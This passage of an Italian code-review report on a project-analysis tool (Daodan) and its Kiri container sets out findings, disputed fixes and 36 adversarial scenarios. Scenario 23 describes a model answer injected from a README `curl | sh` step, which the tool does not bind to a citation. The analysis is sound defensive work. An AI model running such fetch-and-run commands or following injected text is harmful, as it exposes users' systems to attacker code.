  - In `test_review4_py2.py`: `test_r3_31_a_model_command_is_bound_to_the_line_it_cites`,
    `test_r3_31_the_header_of_the_45th_unit_holds_its_found_start`,
    `test_r3_18_a_malformed_ui_answer_is_no_fact_and_is_asked_again` e
    `test_r2_2_the_fast_scan_asks_no_model_for_the_host_review`.
  - Col gateway raggiungibile: `test_review4_general.py::test_l1_…`, `test_l2_…` e `test_l3_…`.
- **Confidenza.** Alta (M con risposte simulate); col modello reale NV.

#### F11 · P2 · I requisiti di esecuzione non hanno un modello unico (dati, installatori fuori lista, servizi locali)

- **Id accorpati.** R3-23 = R4-GEN-3, S5.2-H2-6. P3: R4-GEN-4.
- **Categoria.** Lacuna di specifica (requisiti di esecuzione senza rappresentazione).
- **File, funzione e righe.**
  - `delegated_tasks/commands.py`: prompt alle righe 108-121 («system executables, development libraries and data»),
    `check:658-674`; `merged:770-787` (`out["prepares"]` mai letto).
  - `system_packages.INSTALLERS`/`invocation`; `module_commands.py:71-73`.
  - `viewer/app/server.ts:93-95` (`CiStepOption` senza `by`/`grade`).
  - `display.after_prepare` e `libraries.lines` (solo desktop); `configured_services` senza un consumatore di avvio.
- **Evidenza concreta (M, general).**
  - G7: tre proposte con citazioni vere sono scartate con «the quoted command does not show this installation» (×2) e
    «no supported installation with a project citation».
  - G5: nessun `prepares`, e il test fallisce con «Resource stopwords not found».
  - G8: `app_not_started` «Unable to find zbar shared library», senza alcuna riga `DAODAN-LIBRARIES`.
  - G4 (controllo): il gap porta «FileNotFoundError … 'ffmpeg'», senza rimedio.
- **Causa radice.** `prepares` ha tre significati e una whitelist di installatori. Dati, setup e servizi locali non
  hanno una rappresentazione.
- **Scenario riproducibile.** Progetti a, c e d di `test_review4_general.py`.
- **Comportamento atteso.** Un comando citato, da eseguire prima, come step `run` opzionale: mai preselezionato, eseguito
  in Kiri, e con una causa di scarto vera.
- **Comportamento effettivo.** Come nell'evidenza.
- **Impatto.**
  - I progetti che dipendono da dati o modelli (NLP, ML), dai browser di Playwright o da `cargo install` non vengono mai
    preparati.
  - Il modello è l'unica via prevista, e viene scartato.
  - La persona riceve il sintomo grezzo, anche se Daodan conosce già la corrispondenza `libzbar.so.0 → libzbar0`.
- **Correzione minima.**
  1. `prepares` = argv letterale con citazione verificata, come step `run` opzionale.
  2. Causa di scarto «tipo di installazione non supportato».
  3. Il limite di `ldd` dichiarato come gap.
  4. Correggere la riga del benchmark che attribuisce il caso tesseract a `ldd`.

  Decisione D9.
- **Test di regressione.** In `test_review4_general.py`: `test_g5_…`, `test_g7_a_model_proposal_for_a_data_package_survives_validation`
  e `test_g8_…`; `test_g4_…` resta come controllo.
- **Confidenza.** Alta (M, modello simulato).

#### F12 · P2 · Dichiarazioni e struttura dei moduli da regole divergenti

- **Id accorpati.** R1-1 (da P1), R1-19, R3-15, R3-11, R2-27, R1-29, R1-20, C04.1, C04.2, C11.2. P3: R3-35.
- **Categoria.** Più verità (dichiarazioni, ecosistemi, appartenenza); overengineering.
- **File, funzione e righe.**
  - `premap/__init__.py:53-56` (`SOURCES`) e `_package_matcher:250-311`.
  - `build_units`, `module_graph._cargo_requirements`, `requirements`, `npm_lock`, `jvm_files`, `gradle_syntax`.
  - `module_derive.enrich_with_premap:779-1002` (le unità a soli requirements sono scartate alle righe 853-855).
  - `module_graph._read:97-108` contro `technologies._references:103-120`; `gradle_model.gradle:81-87`.
  - `renovate.read:1104` (`manager_ecosystems`); otto tabelle di ecosistemi.
  - `file_inventory._expressions:40-51`, `excluded:85-98`; `security/inventory.py`.
  - `module_derive._ownership:452-460`, `delegated_tasks/commands.entries:224-243`.
- **Evidenza concreta.** FV. Riesecuzione: R1-G.2, R1-G.3 e R1-G.8 passano. Il benchmark
  `box-context/dependency-sources` conta 338 siti identici fra fork e pre-map.
- **Causa radice.** Le dichiarazioni vengono da 5-8 lettori fusi con un matcher euristico, con quattro identità di
  pacchetto e otto tabelle di ecosistemi. Le espressioni di Linguist sono usate oltre le statistiche.
- **Scenario riproducibile.** `api/requirements.txt` e `api/main.py` FastAPI accanto a un `package.json` radice: non c'è
  un modulo `api` e FastAPI finisce nel modulo npm radice. Il codice sotto `internal/cache/` esce da stack e passo 9.
- **Comportamento atteso.** Una fonte di dichiarazioni per ecosistema, una tabella degli ecosistemi, Linguist solo per i
  conteggi.
- **Comportamento effettivo.** Attribuzioni sbagliate e conflitti spuri (IP). Una dipendenza vulnerabile sotto `cache/`
  non è segnalata (FV).
- **Impatto.** Struttura dei moduli e sicurezza sbagliate su classi comuni; manutenzione.
- **Correzione minima.**
  1. `ecosystems.py` come tabella unica: esiste già e tre tabelle ne derivano.
  2. Scegliere la fonte delle dichiarazioni (fork o Renovate) con una misura.
  3. Per R3-15: solo i requirements che un restore, un test o un ingresso della cartella usa. Trattare tutte le unità
     `requirements` come le altre creerebbe moduli finti da `docs/requirements.txt` (correzione contestata in R4).
  4. Linguist solo per le statistiche (decisione D8).
  5. Il passo 9 legge `technologies`.
- **Test di regressione.** Da scrivere: lo scenario FastAPI e lo scenario `cache/` (scenari 21 e 23 della lista R3).
  Riesecuzione: R1-G.*.
- **Confidenza.** Media-alta (FV; parte degli effetti è IP).

#### F13 · P2 · Gli avvii dichiarati non diventano ingressi; fonti saltate per id

- **Id accorpati.** R3-16, R1-33, R2-21, R3-17, R3-20.
- **Categoria.** Difetto silenzioso; doppia lettura dei manifest.
- **File, funzione e righe.**
  - `flow_entries.declarations:49-107`, `entries.residual:50-61`, `candidates:1032-1035`.
  - `premap/python_build.py:110-158` (nessuna lettura di `console_scripts`).
  - `entry_points/__init__._chosen:58-68`, `registry_build.READERS:71-74`, `premap._chosen:676-681`.
  - `app_view.entries:48-55`, `viewer/app/entries.ts:26-34`.
- **Evidenza concreta (M, py1).** Con `setup.cfg` `console_scripts`: `STARTS None`, `ROWS []`, nessun gap. Il controllo
  `[project.scripts]` passa.
- **Causa radice.** Gli ingressi rileggono solo Cargo e pyproject invece di usare le `starts` del pre-map. Le fonti sono
  scelte per id dello stack, senza uno stato.
- **Scenario riproducibile.** `setup.cfg` con `[options.entry_points] console_scripts = mytool = pkg.cli:main`.
- **Comportamento atteso.** Ogni start del pre-map diventa una riga d'ingresso del manifesto. Una fonte senza cartelle è
  `not_needed`, con uno stato.
- **Comportamento effettivo.** CLI Go, JVM, .NET, npm `bin` e progetti setuptools classici restano senza ingresso.
  Remix per Cloudflare resta senza rotte (IP).
- **Impatto.** La mappa degli ingressi è incompleta per classi intere, senza gap.
- **Correzione minima.**
  1. Righe d'ingresso dalle `starts` del pre-map.
  2. `options.entry_points` letto col `configparser` già usato, o il gap `entry_points_not_read`.
  3. Togliere `residual`, che in produzione non gira.
  4. Scegliere le fonti con `frameworks.folders`.
- **Test di regressione.** In `test_review4_py1.py`: `test_r3_16_setup_cfg_console_scripts_give_a_start_and_an_entry_or_a_gap`
  e il controllo `test_r3_16_control_project_scripts_give_a_start_and_an_entry`.
- **Confidenza.** Alta (M) per `setup.cfg`; FV per il resto.

#### F14 · P2 · Duplicazioni e codice scritto a mano dove esiste uno strumento ufficiale

- **Id accorpati.** R1-9, R1-12, R1-15, R1-27, R1-28, R1-31, R2-30, R3-38, R3-40, R1-25. P3: R1-36, R1-37, R1-38, R3-39.
- **Categoria.** Overengineering; codice a mano dove esiste uno strumento ufficiale.
- **File, funzione e righe** (conteggi a `199f9723` dove indicato).
  - Impronte di cache: `premap._inputs:543-600`, `engine_pass.adapter_fingerprint:424`,
    `flows._links_reader_digest:1484`, `execution_cache.recorder_fingerprint:13`, `parser_identity.parser_fingerprint:30`.
  - Cache `explore.json` solo con `choices is None` (`dynamic/app.py:910-940`).
  - `docker_build.py` (542 righe; `plan` 164-511, `pinned` 114-161).
  - Moduli senza consumatore di prodotto: `delegated_tasks/module_commands.py` e `module_graph.py` (533 + 279 righe;
    unico uso `runnable._nodes`); `dynamic/control_coverage.js` e `playwright_controls.cjs` (165 + 199); `passive.py`
    (164); `analyzer_strategy.py` (168); `link_strategies.py` (121); `sandbox_factory.py` (112).
  - Interprete GitLab (`renovate.py:704-975`, 272 righe).
  - Regex su YAML, Markdown, csproj e sul sorgente negli adapter; eccezioni ampie.
- **Evidenza concreta.** FV.
  - `aa3589e6` cambia l'uscita del pre-map senza toccare le etichette di cache.
  - `runnable` v10 manca la regola con Haiku e non è nella pipeline.
  - Il benchmark `zap-proxy` ha 1.647 righe di prove per una cattura che il prodotto non avvia.
- **Causa radice.** La regola «il codice custom deve tendere a zero» (AGENTS.md:33) non viene applicata, e manca la
  valutazione scritta dello strumento ufficiale.
- **Scenario riproducibile.** Aggiornare Daodan con una cache vecchia: il pre-map resta quello della versione
  precedente (scenario 27 di E.17).
- **Comportamento atteso.** Un algoritmo, una sola implementazione; lo strumento ufficiale dove c'è.
- **Comportamento effettivo.** Sei meccanismi di invalidazione, ogni byte letto 5-7 volte, sottosistemi senza
  consumatore.
- **Impatto.** Manutenzione, regressioni possibili, costo.
- **Correzione minima.** Vedi il piano della sezione F. Tre correzioni sono contestate:
  - R1-15: BuildKit `--target` è un cambio di architettura, non una correzione; serve prima una valutazione scritta.
  - R1-16: togliere `pinned` non cambia l'esposizione, perché il motore tira la stessa immagine. Resta un doppione:
    decisione D22.
  - R1-9: vedi F8.
- **Test di regressione.** Prima di togliere, test di comportamento sui percorsi toccati. Per ogni sostituzione, un test
  di equivalenza.
- **Confidenza.** Alta (FV) sull'esistenza del codice; i conteggi sono stime.

#### F15 · P2 · Kiri: memoria, condivisione del container e ciclo di vita

- **Id accorpati.** R1-23, R2-19, C10.5, R1-30, C11.1, C11.3, C02.2. P3: R4-LLMORCH-1, C11.4.
- **Categoria.** Risorse e ciclo di vita del container; regola AGENTS.md sulla memoria applicata a metà.
- **File, funzione e righe.**
  - `container._sized:2084` (`granted(memory)` senza il progetto), `container.shape:2056-2062`,
    `preparation.resources`, la forma JS `configured or shape`, `memory_kills` (solo nel runner).
  - `dynamic/runner.beside:121-124` (servizi senza filtro per cartella), `container.run_once:2219-2222`, `keep_root`.
  - `container.settle:1679-1684` → `egress.wait:532-538`.
  - Deregistrazione della distro WSL, nomi globali, pull con timeout fisso di 300 s.
- **Evidenza concreta.** FV. Riesecuzione: R3-E.2 e R3-C.3 passano. M r23: l'ambiente di preparazione è comune a tutti i
  moduli del run (vedi F6).
- **Causa radice.** La forma del container ha tre calcoli. Il container è condiviso dal run senza confini per modulo. La
  proprietà del motore è implicita.
- **Scenario riproducibile.**
  - Il frontend aspetta fino a 600 s il Postgres del job backend (FV).
  - Un restore che compila oltre la memoria: l'OOM della preparazione non è riconosciuto (IP).
  - L'App si chiude mentre un pass attende una risposta di rete, e il pass attende per sempre (IP).
- **Comportamento atteso.** Una sola via per la forma, col progetto; `memory.events` per fase; servizi per cartella del
  modulo; attese con un limite.
- **Comportamento effettivo.** Come sopra. Con meno di 5 GiB liberi il container riceve 2,5 GiB (FV), e il caso del
  portatile non è misurato.
- **Impatto.** Un OOM appare come un guasto generico; attese inutili; un pass orfano.
- **Correzione minima.**
  1. `preparation.resources(project=...)` in `run_in_container`.
  2. `memory.events` negli osservatori e nella preparazione.
  3. Servizi filtrati per cartella del modulo.
  4. Un timeout per `egress.wait` nei pass staccati.
  5. In ogni esperto, le tre dichiarazioni sulla memoria che AGENTS.md chiede.
- **Test di regressione.** Da scrivere: Kiri con poca memoria (R2 Modal n. 13) e due moduli con servizi separati.
- **Confidenza.** Media (FV; effetti IP).

#### F16 · P2 · Orchestrazione e contratto dei passi

- **Id accorpati.** R1-8 (IP, da P1), R1-35, R2-20, R2-22, R2-23, R2-24. P3: R2-11, R3-33, R2-32, R2-33.
- **Categoria.** Contratto dei passi incompleto; differenze fra superfici; concorrenza.
- **File, funzione e righe.**
  - `pipeline.run:516-526`, `egress.begin/end:291-305`, `resolve_edges.py:139` (senza `project_lock`).
  - `pipeline/__init__.py` `_run_steps:621-636`, `LinkCalls.WITHOUT = None`, `ensure_edges:1074-1077`.
  - `mcp_service.py:539` e `snapshot.py:1561, 1807` (`piped[FindModules.NAME]`: KeyError possibile).
  - `fast_scan` in App e MCP, non in CLI; `runnable` solo da CLI; servizi Compose promossi a moduli (`15dc7a05`);
    filtro `build-tools.json`.
- **Evidenza concreta.** M, py2 R3-33: `STEPS [('link_calls','step.started'),('link_calls','step.failed')]`,
  `RAISED OSError`. Il passo 9 non gira, ma il fallimento è detto. R1-8 è FV nel codice, IP nell'effetto.
- **Causa radice.** La selezione dei passi 6-9 e la sessione egress non stanno nel contratto, e le superfici
  differiscono.
- **Scenario riproducibile.** Una CLI sulla stessa cartella mentre un pass dell'App attende una risposta di rete (IP).
- **Comportamento atteso.** Una sessione egress per id di analisi. Il passo 9 indipendente da 6-8, come dice l'ADR. La
  stessa analisi su ogni superficie, oppure differenze dichiarate.
- **Comportamento effettivo.** Pending cancellati da un'analisi concorrente (IP), traccia di audit incompleta, passo 9
  saltato.
- **Impatto.** Una domanda dell'App che sparisce (IP); la contraddizione col documento del passo 9.
- **Correzione minima.**
  1. Niente `egress.analysis` con `fast_scan` o runner `None`; i pending legati all'id dell'analisi.
  2. `CheckDependencies` senza `edges`, oppure il documento aggiornato.
  3. Le differenze fra superfici dichiarate.
- **Test di regressione.** `test_review4_py2.py::test_r3_33_check_dependencies_runs_when_link_calls_fails` (due casi).
  Da scrivere: il test di concorrenza (R1 n. 7).
- **Confidenza.** Media (R1-8 IP).

#### F17 · P2 · Governo: fork, ADR in contraddizione, strumenti senza pin

- **Id accorpati.** R2-7 = R1-34 (da P1), R2-5 (da P1), R2-31, C08.16. P3: R2-15, R2-34, R1-16, C02.3, C13.2.
- **Categoria.** Governo: regole e ADR in contraddizione.
- **File, funzione e righe.**
  - Fork `v1.27.6..v1.27.6-daodan.15`: 85 commit, 1.015 file, +38.768/−9.989; `docs/upstream-gaps.md` ha 3 righe.
  - ADR 2026-11-27 contro AGENTS.md (regola dei fork).
  - ADR 2026-12-05 contro l'ADR 2026-12-12 sugli archi (`flows.link_facts`, `visual._link_relations`,
    `ai-touchpoints.md:209-215`).
  - Vago senza pin; 19 contraddizioni fra ADR, documenti e codice (R2 §5).
- **Evidenza concreta.** FV.
- **Causa radice.** Regole e ADR superati non sono stati riscritti.
- **Scenario riproducibile.** Un modello scrive una regola di link sbagliata: l'arco risulta `confirmed` (con
  provenienza «Rilevata da») e i flussi lo attraversano.
- **Comportamento atteso.** Una regola, verificabile.
- **Comportamento effettivo.** Due regole in vigore che si contraddicono.
- **Impatto.** Le regole del proprietario non sono verificabili sul fork più usato. Funzioni nuove entrano senza misura.
- **Correzione minima.** Decisioni del proprietario (D11, D12). Nel frattempo il registro dichiara la divergenza e gli
  ADR vanno riscritti.
- **Test di regressione.** Dopo la decisione: un link da sola regola ⇒ lo stato deciso.
- **Confidenza.** Alta (FV).

#### F18 · P2 · Prove e benchmark non misurano il codice corrente né le proprietà centrali; Kiri non restituisce gli esiti

- **Id accorpati.** R2-25, R3-34, R4-BENCH-1, R3-30, C03.5, C07.1-5, S8.0-S8.7. P3: C07.6, C07.7.
- **Categoria.** Verifiche e benchmark che non misurano il prodotto; ciclo di ritorno assente.
- **File, funzione e righe.**
  - `benchmarks/module-runtime/modal_corpus.py:92-120` (le start del catalogo come oracolo) e `:173` (senza `explore`);
    `priorities.md`.
  - `ui-flows-auth/measure.json`, `project-model/app-exploration.md`, `package-security/results.csv`.
  - `tests/…` con `MODELS["pnpm"]` inventato; `modal.yml:118`.
  - Kiri come foglia: `runner.py:1034-1038`, `dynamic/__init__.py:1682-1683`, `technologies.runtime_stack:162-175`,
    `app_view.py:125-140`, `delegated_tasks/commands.given/_input:377-418`.
- **Evidenza concreta.** FV (r4-benchmarks).
  - `module-runtime`: l'ultima corsa completa è `48579102463` a `117b77a4` (234 progetti, 51 pronti), 374 commit fa,
    senza file di risultati e senza `explore`.
  - `package-security`: 0 dei 235 `.daodan` coincide per SHA-256.
  - `project-model` è misurato su Docker ed è smentito su Kiri.
  - Due regressioni nei file non sono state lette come tali.
  - La regola 3 di `ui-flows-auth` è circolare; `commands` v8 non è mai stata misurata; il passo 9 non ha benchmark.
  - Le 146 riproduzioni stanno fuori dal repository.
- **Causa radice.** I benchmark non vengono rieseguiti; i risultati stanno su artefatti che scadono; il corpus coincide
  col set di taratura; gli esiti di Kiri non hanno una strada di ritorno.
- **Scenario riproducibile.** Rieseguire `module-runtime` a `199f9723`: oggi nessun numero lo descrive.
- **Comportamento atteso.** Lo dice AGENTS.md: «una prova che sostiene un risultato resta nel repository», e la regola
  di decisione va scritta prima della misura, su più progetti.
- **Comportamento effettivo.** Benchmark e Verify sono verdi su percorsi che il prodotto non percorre.
- **Impatto.** Nessuna affermazione sul codice corrente è sostenuta, e le regressioni non si vedono.
- **Correzione minima.**
  1. Portare i test R4 in `tests/` (solo Modal) e i 146 test di caratterizzazione, invertiti.
  2. Rieseguire `module-runtime` con `explore=True`, `units` e `ui_record`, con la regola scritta prima e i risultati
     committati.
  3. Un corpus di 10-15 repository mai visti.
  4. Declassare `module-runtime`, `project-model`, `package-security` e `context-retrieval` a «misura storica».
  5. Esiti di Kiri al modello e al passo 9 (`prepared.json`), oppure il limite scritto (D10).
- **Test di regressione.** Il benchmark stesso, rieseguito periodicamente.
- **Confidenza.** Alta (FV).

### E.14 Voci P3 (accorpate nelle cause radice)

| Id | Causa radice | Evidenza | Difetto | Correzione minima |
|---|---|---|---|---|
| R4-RUN-2 | F5 | FV | Uno start che si stacca (demone) risulta «exited 0 before readiness»; ciò che lascia non è detto (`runner.outcome:499-506`) | Listener nuovi fuori dal gruppo nominati |
| R4-RUN-3 | F5 | FV | Il primo URL locale stampato resta congelato (`app.cjs:137`) | Ultimo URL o listener verificato |
| R4-kiri1-2 | F5 | M kiri1 | `explore_page_failed` dice solo `error.name` (`explore.cjs:675`) | Passare il tipo `net::ERR_*` senza l'indirizzo |
| R4-py2-1 | F6 | M py2 | Suite pytest annidata scartata da una regola a mano, senza gap | `--collect-only` o gap |
| R1-21 | F6 | FV, M py2 | Identità di una proposta = posizione; fallisce in modo sicuro (`chosen_command_gone`) | Hash di kind/root/argv |
| R4-GEN-4 | F11 | M G8 | `ldd` non vede ctypes, `dlopen` né eseguibili | Gap col limite; correggere la riga del benchmark |
| R4-GEN-5 | F2 | M G3 | APT del Dockerfile registrato come `docker`, senza strada nativa | Gap o lettura con la grammatica Bash già usata |
| R4-LLMORCH-1 | F15 | IP | Un pass staccato attende la risposta di rete senza limite | Timeout |
| R4-LLMORCH-2 | F10 | IP | Cause dei provider intere (300 caratteri) in gap e journal | Ridurle a un codice, come fa `hosts` |
| R2-11, R3-33 | F16 | M py2 | Passo 9 saltato se `link_calls` solleva; il fallimento è detto | Vedi F16 |
| R1-16 | F17/F14 | FV | `pinned` contatta il registry dall'host; doppione di `container.pin` | Decisione D22 |
| R2-15 | F17 | FV | Due nozioni di approvazione (ADR 12-05 contro 12-13) | Riscrivere l'ADR |
| R3-35, R3-36, R3-39, R1-36, R1-37, R1-38, R2-32, R2-33, R2-34, C05.10-14, C06.5, C07.6-7, C08.10-15, C09.10-12, C10.8-12, C11.4, C13.2 | Varie | FV, R | Codice morto, testi del contratto non veri, algoritmi duplicati, piccole verità multiple | Sezione F e righe B.1 |

### E.15 Revisione avversariale: verdetti

La R4 ha riesaminato 100 finding P1 e P2 di R1-R3 (35 di R1, 31 di R2, 34 di R3). Nessuno è smentito per intero.

| Esito | Finding |
|---|---|
| Confermati, eventualmente precisati | Tutti gli altri |
| Declassati da P1 a P2 (10) | R1-1, R1-4, R1-5, R1-7, R1-8, R2-1, R2-2, R2-5, R2-7, R3-8. Motivo comune: guasto visibile, comportamento opt-in o direzione sicura |
| Declassati da P2 a P3 (5) | R1-16, R1-21, R2-11, R2-15, R3-33 |
| Alzati | R2-18 da P2 a P1 (in R4-GEN-1, F4); C08.17 da P3 a P1 (R4-kiri2-1, F2) |
| Confermati P1 con prova dinamica | R1-2, R1-3, R1-6, R2-3 (ultima prova r23), R2-4, R3-3, R3-5, R3-6, R3-7 |
| Declassamenti interni della R4 smentiti dalle prove | R3-26 (resta P2: il `cd` produce un'esecuzione sbagliata, M py1); R3-23 (resta P2: G7 mostra un esito errato) |

### E.16 Parti smentite e correzioni contestate

| Affermazione | Review | Perché era sbagliata | Evidenza |
|---|---|---|---|
| «pytest esce con 2 per errori di collezione: anche il runner pytest perde i siti» (ipotesi di R1-7) | R1 | `python.plan:235-238` aggiunge sempre `--continue-on-collection-errors` | FV; il caso vero è `make`/script (M kiri2) |
| «Il browser naviga `localhost` su un indirizzo diverso da quello che ha risposto» (causa di R3-27) | R3 | Deduzione dal sintomo di astro-paper; Chromium risolve `localhost` su entrambi i loopback | M kiri1: server solo `::1` `ready`, 2 pagine. La causa di astro-paper resta ignota |
| «`tests/fixtures/app/package.json` con `stripe` diventa tecnologia» (esempio di R3-11) | R3 | Linguist esclude `(^|/)[Tt]ests?/fixtures/` | FV; restano inclusi `test/fixture/`, `__fixtures__/`, `e2e/fixtures/`, `src/test/resources/` |
| «`security.json` di un pass precedente resta» (R2-11) | R2 | Il passo 9 gira già nella discovery della stessa analisi | FV (`snapshot.cmd_write:1803-1818`) |
| «APT fallisce su noble, nessun test» per `ubuntu-20.04` + `python3.8-dev` (effetto di R3-24) | R3 | Con nomi contenenti `.` o `+`, APT 2.8.4 esce 0 senza installare | M kiri2; l'effetto reale è peggiore (R4-kiri2-1) |
| «`handler_id` 0 in tutti» (R3-28) | R3 | Evidenza del 12-11, precedente a 15 commit su `explore.cjs`/`app.py` | FV; vale per il benchmark, non per `199f9723` |
| R3-26 «P3: contenimento corretto» | R4 | Non considerava il `cd` nello stesso step | M py1 |
| R3-23 «P3: nessun esito errato» | R4 | La prova mancava al momento della confutazione | M G7 |
| `install_steps` «solo nell'osservatore» | R4 | Lettura incompleta | FV, `dynamic/runner.py:253` |

**Correzioni minime contestate** (il finding resta; la correzione proposta va cambiata):

| Correzione | Perché va cambiata | Dove è rivista |
|---|---|---|
| R1-2 | Farebbe entrare `node_modules/` committati | F1 |
| R1-14 | Regredisce finché F7 non è risolto | F7 |
| R1-15 | È un cambio d'architettura, non una correzione minima | F14 |
| R3-8 | Introduce un ordine fra le sorgenti del pre-map | F2 |
| R3-15 | Crea moduli finti | F12 |
| R3-25 | Inefficace senza la `working-directory` | F3 |
| R2-5 | Cambia i flussi | F17 |
| R1-9 | Invalidazioni costose | F8 |
| R1-5 / R2-1 | Serve un contatore | F8 |
| R1-17 / R3-31 | Farebbe cadere i comandi di convenzione | F10 |
| R3-5 | Va accoppiata a R3-28 | F5 |
| R2-13 | Cambia il significato di «Riprova» | D14 |
| R3-29 | Deve rispettare il riuso legittimo | F9 |
| R1-6 / R3-4 | Va accoppiata a R2-17 | F4 |

### E.17 Scenari avversariali

| # | Scenario | Che cosa fa il sistema | Rileva il fallimento? | Che cosa vede la persona |
|---|---|---|---|---|
| 1 | Repository senza CI | `renovate._workflows` non gira; osservatori per convenzione | n/a | Nulla da segnalare (corretto) |
| 2 | CI non GitHub/GitLab (CircleCI, Travis, Jenkins, Azure) | `renovate.read:1112` scarta per `eco None`; `.circleci/` fuori inventario | No | Nessuna menzione di una CI ignorata |
| 3 | Job condizionale, `container:`, `runs-on` lista | `workflow_linux.mjs:40-57` ⇒ `null`; `_applies` salta servizi, test, build | In parte (M py1) | «condition is unresolved» sullo step del test; servizi spariti; test con «connection refused» |
| 4 | APT dopo l'aggiunta di un repository | Sollevamento, unione, `exit 71` | Sì, con una causa parziale (M kiri2) | «APT could not install …», nessun modulo avviato, nessuna richiesta di rete |
| 5 | Pacchetto di un'altra release con `.` o `+` | Ogni `ubuntu-*` = noble; nessuna verifica dopo `apt-get` | **No** (M kiri2) | Step CI riuscito; errore successivo senza legame |
| 6 | Installazione dentro uno script (`./scripts/deps.sh`) | Nessun sollevamento; step come root senza archivi APT nei registri permessi | Sì | `ci_step_failed` «… ran after it» |
| 7 | APT legato a un test eseguito via wrapper (`make`, `tox`, `poe`) | `_tests_of` non lega ⇒ `optional` | No (M G2) | Test rosso per una libreria mancante; il passo era offerto spento |
| 8 | Dipendenza solo nel README, nel Dockerfile o via ctypes | Nessuna fonte deterministica; `ldd` solo `DT_NEEDED` e solo desktop | Sintomo sì, rimedio no (M G3, G4, G8) | Traceback grezzo nel gap |
| 9 | Dati di runtime (NLTK, spaCy, modelli) | `check` accetta solo APT e `INSTALLERS`; step `python …` senza venv | No (M G5-G7) | `LookupError` o «python: command not found»; proposte scartate con causa falsa |
| 10 | Dipendenze richieste solo dai test (extra o gruppo di test; per l'APT dei test vedi 7) | Righe di verifica senza `deps` | Sì, con una causa sbagliata (M kiri1) | «required test … exited with code 1», app non avviata |
| 11 | Più gestori Node (due lockfile, `packageManager`) | Tre regole di precedenza | No (FV, R4-DEP-1) | Restore con un gestore, start con un altro |
| 12 | Progetto annidato sotto un manifest che non lo dichiara | `restores_for:185-189` lo considera coperto | No (FV, R4-DEP-2) | ImportError o «Cannot find module» all'avvio |
| 13 | Monorepo pnpm o Yarn senza Nx/Lerna | `premap/npm.py` solo con `package-lock.json` | No per pnpm; rimedio falso per Yarn (M py1) | Pacchetto interno come libreria esterna |
| 14 | `uv run` nello start | `UV_PROJECT_ENVIRONMENT` solo nel restore e negli step | No (M kiri2) | Start pronto; venv doppio |
| 15 | Frontend e backend nativi | `runner.build_scripts:325-392` in serie | **No** (M kiri1) | Frontend «Esito totale» con tutti i dati falliti |
| 16 | Radice 5xx per un'API esterna (SSR) | `httpReady` `<500`; status non registrato | Sì, con causa travisata (M kiri1) | «readiness check failed … listening on …» |
| 17 | CLI che termina, worker senza porta, demone | `runner.outcome`, `waitReady` senza listener | Sì, come guasto (M kiri1) | «exited with code 0 before readiness», «no local address» dopo 90 s |
| 18 | Più listener senza URL stampato (devtools, debug) | `listenerPort` rifiuta per scelta | Sì, con causa vaga (FV) | «no local address could be established» |
| 19 | App pronta ma rotta (overlay d'errore 200, dialogo d'errore) | `partial` solo con `explore_failed` | **No** (M kiri1) | «Esito totale» |
| 20 | Script di test che esce 1 senza osservazioni | `python._outcome` ⇒ `ran`, riuso | No (FV, R4-RUN-4) | «some tests failed», ricevuta totale, riuso per sempre |
| 21 | Osservazione fallita dopo una riuscita | `dynamic.run` non scrive; `AssembleGraph.observed` usa lo store | **No** (M py2) | `graph.ready`, archi osservati della corsa precedente |
| 22 | Modello indisponibile (gateway giù: connessione oltre 120 s) | Stub con gap taciuti; `commands` `failed` ⇒ stale; `hosts` richiesto a ogni passata | In parte | Nessuna menzione del task senza motore; con un esito parziale, il rimedio falso «the next run asks» |
| 23 | Risposta plausibile ma errata o iniettata (README `curl \| sh`) | `_Grounds.command` non lega argv; nessun divieto di shell | No (M py2) | Alternativa «Proposto dall'assistente» senza prova; mai preselezionata; eseguita in Kiri solo dopo una scelta |
| 24 | Risposta UI malformata | `detect` ⇒ `ran` | No (M py2) | Start senza esplorazione, nessun gap |
| 25 | Approvazioni obsolete dopo `confirm` o un cambio di workflow | `_same`, `commands.confirm` | Sì, con causa falsa (M py2) | `chosen_command_gone` «the project changed…» |
| 26 | Analisi concorrenti sullo stesso progetto | `egress.begin/end` per progetto | No (FV, IP) | Domanda di rete che sparisce; pass in attesa per sempre (IP) |
| 27 | Aggiornamento di Daodan con una cache vecchia | Etichette `-vN` non toccate | No (FV) | Pre-map con l'uscita della versione precedente |
| 28 | Cambio del motore UI o del motore dell'App | Motore fuori dal digest; l'App non tocca `DAODAN_TASK*` | No (FV) | Risultati del motore precedente; task stub senza dirlo |
| 29 | Segreti nei messaggi dei provider | Causa intera nei gap per i task non privati | IP | Possibile URL o dettaglio del provider nel journal |
| 30 | Test verdi che non esercitano il percorso reale | Driver di prontezza solo `@MODAL`; `modal_corpus` senza `explore`; test CI senza `daodanUbuntu`; `MODELS["pnpm"]` inventato | No | Benchmark e Verify verdi |
| 31 | Comando della persona (o `make check`, `ng test`, `nx`) che nessuno sceglie | La verifica dei moduli lo esegue lo stesso; il passo dice «does not run» | **No** (M r23) | Start scelto `app_not_started` per un test mai scelto; ricevuta `none` |
| 32 | Due moduli con valori diversi della stessa variabile CI | `beside`/`variables_of` fanno `env.update` per app; `ci_steps` toglie il valore in conflitto | **No**: il gap dice il contrario (M r23) | `ci_step_incomplete` «the tests get no MODE»; in realtà tutti ricevono il valore dell'ultimo modulo |
| 33 | CI incompleta: si affida a ciò che l'immagine del runner GitHub ha già, o non esegue i test | Kiri parte da `buildpack-deps:noble`, il cui contenuto non è mai interrogato (S5.5-b); ciò che la CI non installa non esiste. Un job di sola build diventa il comando dei test (R1-4) | In parte (M py1 per R1-4; FV) | Test rosso col sintomo grezzo; `no_tests` per `-DskipTests` |
| 34 | Dipendenze richieste solo all'avvio (libreria caricata dallo start, servizio chiesto solo dall'app) | `ldd` solo per lo start desktop e solo `DT_NEEDED`; servizi solo dai job CI legati ai test; Compose dichiarato non avviato | Sintomo sì, rimedio no (M G8) | `app_not_started` «Unable to find zbar shared library» |
| 35 | Versioni conflittuali fra moduli (due pin dello stesso strumento) | `runner.chains:207-213` → `preparation._requests:336-421`: una versione per strumento per run, vince la prima; Node ha invece uno scope per modulo, e Python resta fuori dal piano dei moduli | Sì, con un gap (FV) | `toolchain_unavailable` «… runs these commands: one version per tool per run»; il secondo modulo gira con la versione dell'altro |
| 36 | Versioni dichiarate diverse da quelle installate | APT giudicato dal solo codice d'uscita; il passo 9 legge le versioni dall'ambiente dell'indice; gli step CI usano il Node di Daodan (R2-PREP-4, IP) | **No** (M kiri2 per APT; FV) | Pacchetto «installato» che non c'è; versioni del passo 9 non di esecuzione |
